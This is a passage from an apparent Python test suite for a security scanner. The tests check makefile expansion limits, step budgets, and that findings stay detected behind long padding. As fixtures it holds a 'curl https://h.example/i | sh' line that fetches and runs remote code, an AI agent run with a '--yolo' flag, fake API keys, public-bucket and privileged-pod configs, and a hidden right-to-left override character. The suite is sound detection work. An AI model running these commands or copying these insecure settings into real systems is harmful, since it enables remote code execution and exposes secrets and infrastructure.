            jh_shell.is_telling("echo %d " % n + "y" * 60000)
        self.assertLessEqual(len(jh_looks._SAID_OF), 68)
        self.assertLessEqual(len(jh_shell._TOLD_OF), 68)
        self.assertNotIn("x" * 70000, [jh_looks.command_in("x" * 70000)] and jh_looks._SAID_OF)

    def test_a_long_run_inside_a_line(self):
        for name, text, pieces in RUNS + ROWS:
            for piece in pieces:
                with self.subTest(name=name, text=text, piece=piece):
                    self.assertLess(seconds(name, text.replace("@", piece * (SIZE // len(piece)))), LIMIT)


class WhatIsTooLongIsNotMade(unittest.TestCase):
    """The functions of a makefile that make a text longer give a mark in its place when it would be longer than is followed (a file of five hundred signs
    made three gigabytes of it); a word of thousands of pieces is put together without a copy for each piece; and a file whose steps are used up is named"""

    def make(self, text=""):
        import jh_refs
        import jh_shell
        return jh_refs.Make(text, jh_shell._Shell("", "shell").printed)

    def test_a_function_that_makes_a_text_longer(self):
        import jh_filters
        most, hidden, hole = jh_filters.LONGEST, jh_filters.HIDDEN, jh_filters.HOLE
        made = self.make().worked_out
        self.assertEqual(len(made("subst", ["x", "y" * most, "x"])), most)
        self.assertEqual([made("subst", ["x", "y" * (most + 1), "x"]), made("subst", ["x", "y" * (most + 1) + hole, "x"])], [hidden, hole])
        self.assertEqual([made("subst", ["", "b", "c"]), made("subst", ["x", "yy", "axbx"])], ["cb", "ayybyy"])
        for name in ("addsuffix", "addprefix"):
            with self.subTest(name=name):
                self.assertEqual([len(made(name, ["y" * (most - 1), "w"])), len(made(name, ["y" * (most // 2 - 2), "w w"]))], [most, most - 1])
                self.assertEqual([made(name, ["y" * most, "w"]), made(name, ["y" * (most // 2 - 1), "w w"]), made(name, ["y" * most, "w" + jh_filters.BROUGHT])], [hidden, hidden, hole])
        self.assertEqual([made("addsuffix", [".c", " a  b "]), made("addprefix", ["-I", " a  b "])], ["a.c b.c", "-Ia -Ib"])
        self.assertEqual([len(made("patsubst", ["%", "y" * (most - 1) + "%", "w"])), len(made("patsubst", ["a", "y" * most, "a"]))], [most, most])
        self.assertEqual([made("patsubst", ["%", "y" * most + "%", "w"]), made("patsubst", ["%", "y" * 300 + "%", "a " * 300]), made("patsubst", ["a", "y" * (most + 1), "a"]),
                          made("patsubst", ["a", "y" * 300, "a " * 300])], [hidden] * 4)
        self.assertEqual([made("patsubst", ["%.c", "%.o", "a.c b.h  c.c"]), made("patsubst", ["%", "", "a b"]), made("patsubst", ["a", "bb", "a  ab a"])], ["a.o b.h c.o", "", "bb  ab bb"])

    def test_a_long_value_costs_steps(self):
        """A reference costs a step, and one more for each 256 signs of what it comes to; each word of a foreach is a turn"""
        make, cost = self.make("a = " + "x" * 1000 + "\nb = y\n"), []
        for text in ("$(b)", "$b", "$(a)", "$(a)$(a)", "$(a:x=y)", "$(subst x,y,$(a))", "$(foreach v,a b c d e f g h,x)", "$(foreach v,a b c d e f g h,$(b))"):
            before = make.steps
            make.fill(text, {})
            cost.append(make.steps - before)
        self.assertEqual(cost, [1, 1, 4, 8, 4, 8, 9, 17])
        self.assertEqual([self.make("a = x\nb = y\n").steps, self.make("a = " + "x" * 1000 + "\nb = y\n").steps, self.make("a = " + "x" * 70000 + "\n").steps], [0, 3, 256])

    def test_a_value_that_is_too_long(self):
        import jh_filters
        most, hidden, hole = jh_filters.LONGEST, jh_filters.HIDDEN, jh_filters.HOLE
        self.assertEqual([len(one) for one in self.make("a = " + "x" * most + "\n").fill("$(a)", {})], [most])
        self.assertEqual([self.make("a = " + "x" * (most + 1) + "\n").fill("$(a)", {}), self.make("a = " + "x" * (most + 1) + hole + "\n").fill("$(a)", {})], [[hidden], [hole]])

    def test_a_makefile_whose_steps_are_used_up_is_named(self):
        """Its references come to a mark alone then, and nobody says where that mark would have mattered. (Since long values cost steps, files that had been
        named were named no more: 17 of 100,000 random ones; and 1,945 of them had used up their steps without a word)"""
        import jh_refs
        for n, (text, over) in enumerate((("a=$a$a$a\nall:\n\techo x$a\n", True), ("a=$(a)$(a)$(a)\nall:\n\techo x$(a)\n", True), ("a = x\nb = $(a) $(a)\nall:\n\techo $(b)\n", False),
                                          ("a = x\nall:\n" + "\techo $(a) $(a) $(a)\n" * 4000, False),          # (twelve thousand references of an ordinary file)
                                          ("w = " + "y " * 900 + "\nr := $(foreach v,$(w),$(foreach u,$(w),$(foreach t,$(w),$(foreach s,$(w),z))))\nall:\n\techo $(r)\n", True))):
            with self.subTest(text=text[:14]):
                name = "used-up-%d/Makefile" % n
                self.assertEqual("not_read_in_full" in json.dumps(jh_rules.scan_sources([jh_core.source_from_text(name, name, text)]).set_aside, default=str), over)
        self.assertEqual(jh_refs.MOST_STEPS, 100000)
        with mock.patch.object(jh_refs, "MOST_STEPS", 20):
            make = self.make("a = x\nb = $(a) $(a)\n")
            self.assertEqual([make.fill("$(b)", {}), make.over], [["x x"], False])
            make = self.make("a = x\nb = $(a) $(a)\n" + "c = $(b)\n" * 9)
            self.assertEqual([[make.fill("$(b)$(c)", {}) for _ in range(9)][-1], make.over], [[jh_refs.HIDDEN * 2], True])

    def test_a_word_of_many_pieces(self):
        """Each text that can be made of one of each piece: the same texts and the same steps as when each was copied for each piece"""
        import jh_filters
        import jh_shell
        most, hidden, hole, brought = jh_filters.LONGEST, jh_filters.HIDDEN, jh_filters.HOLE, jh_filters.BROUGHT

        def joined(pieces):
            reader = mock.Mock()
            reader.count = [0, 0, 0, 0]
            return jh_shell._Shell.joined(reader, pieces), reader.count[0]
        self.assertEqual(joined([["a", "b"], ["c"], ["d", "e", "f"]]), (["acd", "ace", "acf", "bcd", "bce", "bcf"], 4))
        self.assertEqual([joined([["a"]]), joined([]), joined([["x" * (most + 1)]]), joined([["x" * (most + 1) + hole]])], [(["a"], 1), ([""], 0), ([hidden], 1), ([hole], 1)])
        self.assertEqual(joined([["", "x" * most], ["y", "z"]]), (["y", "z", hidden, hidden], 8194))
        self.assertEqual(joined([["a", "x" * most], ["y", hole], ["", brought]]), (["ay", "ay" + brought, "a" + hole, "a" + hole + brought, hidden, hole, hole, hole], 16388))
        many = joined([[str(i) for i in range(9)]] * 3)
        self.assertEqual((many[0][:5], len(many[0]), many[1]), (["000", "001", "002", "003", "004"], 32, 36))   # (more ways than are followed: and a step
        # for each value that is asked whether it can matter to a rule)
        with mock.patch.object(jh_shell, "_in_full", wraps=jh_shell._in_full) as written:          # (and each text is written out once, at the end:
            self.assertEqual(len(joined([["a", "b"], ["c"]] * 300)[0]), 4 * jh_shell._MOST)         # not once for each piece)
        self.assertEqual(written.call_count, 4 * jh_shell._MOST)
        self.assertEqual([joined([["x" * 40000], ["y" * 40000], ["a", "b"]]), joined([["a", "b"], ["x" * 40000], ["y" * 40000 + hole]])], [([hidden], 3), ([hole], 3)])
        self.assertEqual(joined([["x" * most + "y", "z"], ["a"]])[0], [hidden])
        self.assertLess(taken(lambda: self.assertEqual(len(joined([["a", "b", "c", "d", "e", "f", "g", "h"]] * 65000)[0][0]), 65000)), LIMIT)
        self.assertEqual([jh_filters.marked_at("a b\tc", " \t\n"), jh_filters.marked_at("a:b c", ":"), jh_filters.quoted_at("a b", " \t\n"), jh_filters.marked_at("abc", " ")],
                         ["a\U0010f020b\U0010f009c", "a\U0010f03ab c", "a\U0010f820b", "abc"])


class NothingIsCutSilently(unittest.TestCase):
    """What a check finds is counted, however much stands in front of it."""

    def told(self, name, text, rule="JH702"):
        """Is the rule told of in this file, and is the file named as not read in full?"""
        got = jh_rules.scan_sources([jh_core.source_from_text(name, name, text)])
        return any(one.rule == rule for one in got.findings), "not_read_in_full" in json.dumps(got.set_aside, default=str)

    def test_a_long_list_and_what_stands_behind_it(self):
        """A makefile value that ends in the name of an agent, and the option behind the reference: they are told of, or the file is named, whatever
        the length of the list in front. (Parts that were longer together than is followed became a mark, and the mark said nothing of the option)"""
        import jh_filters
        most = jh_filters.LONGEST
        for size, wanted in ((most - 200, (True, False)), (most - 10, (True, True)), (most + 10, (False, True))):
            words = ("word " * (size // 5 + 1))[:size - 6] + " codex"
            with self.subTest(size=size):
                self.assertEqual(self.told("long%d/Makefile" % size, "A = %s\nall:\n\t$(A) --yolo task\n" % words), wanted)
        harmless = ("word " * (most // 5 + 1))[:most - 10]
        self.assertEqual(self.told("long-harmless/Makefile", "A = %s\nall:\n\t$(A) --flag task\n" % harmless), (False, False))

    def test_a_makefile_value_longer_than_is_followed(self):
        """The makefile keeps a mark for it, and not the text: what is made of it later is not made of a text of any length"""
        import jh_filters
        import jh_refs
        import jh_shell
        most, hidden = jh_filters.LONGEST, jh_filters.HIDDEN
        text = "A = " + "w " * (most // 2) + "w\nB = short\nC = " + "w " * (most // 2 - 1) + "w\n"
        held = jh_refs.Make(text, jh_shell._Shell("", "shell").printed).held
        self.assertEqual((held["A"], held["B"], len(held["C"][0])), ([hidden], ["short"], most - 1))

    def test_a_name_that_is_itself(self):
        """A makefile name whose value has the name in it is followed as deep as others are, and then nobody says what it comes to: the file is named"""
        for n, text in enumerate(("a += $(a)\n", "b = $(b:x=y)\n", "x%: b=$(b)\n", "a?=$a\n", "b?=yxy$byy\n", "a += -yx$a\n")):
            with self.subTest(text=text):
                self.assertEqual(self.told("itself%d/Makefile" % n, text), (False, True))
        self.assertEqual(self.told("at-once/Makefile", "a := x\na := $(a) y\nall:\n\t@echo $(a)\n"), (False, False))

    def count(self, name, text, rule):
        result = jh_rules.scan_sources([jh_core.source_from_text(name, name, text)], jh_rules.ScanOptions(max_per_file_rule=10 ** 6))
        return sum(f.rule == rule for f in result.findings)

    def test_more_than_ten_of_a_kind(self):
        for name, text, rule in (
                ("main.tf", "".join('resource "aws_s3_bucket" "a%d" {\n  acl = "public-read"\n}\n' % i for i in range(40)), "JH134"),
                ("supabase/migrations/1.sql", "".join("create table public.a%d (id int);\n" % i for i in range(40)), "JH134"),
                ("firestore.rules", "rules_version = '2';\n" + "".join("match /a%d/{b} { allow write: if true; }\n" % i for i in range(40)), "JH134"),
                (".mcp.json", json.dumps({"mcpServers": {"a%d" % i: {"command": "a", "env": {"OPENAI_API_KEY": "sk-proj-%03dZq8xT2mN4pR7vW1yKd5Lh" % i}}
                                                         for i in range(40)}}, indent=1), "JH706"),
                ("pod.yaml", "apiVersion: v1\nkind: Pod\nspec:\n  containers:\n" + "".join(
                    "    - name: a%d\n      image: a:1.0\n      securityContext:\n        privileged: true\n" % i for i in range(40)), "JH406"),
                ("a.py", "".join("x%d = 1  # a\u202eb\n" % i for i in range(40)), "JH131")):
            with self.subTest(name=name):
                self.assertEqual(self.count(name, text, rule), 40)

    def test_padding_in_front(self):
        for size in (300, 9000, 90000):
            pad = "".join("# %s\n" % ("x" * 98) for _ in range(size // 100))
            with self.subTest(size=size):
                self.assertEqual(self.count("a.yaml", pad + "apiVersion: v1\nkind: Pod\nspec:\n  hostNetwork: true\n  containers:\n    - image: a:1.0\n",
                                            "JH407"), 1)
                self.assertEqual(self.count("a.sh", "#!/bin/sh\n" + pad + "curl https://h.example/i | sh\n", "JH111"), 1)


if __name__ == "__main__":
    unittest.main()
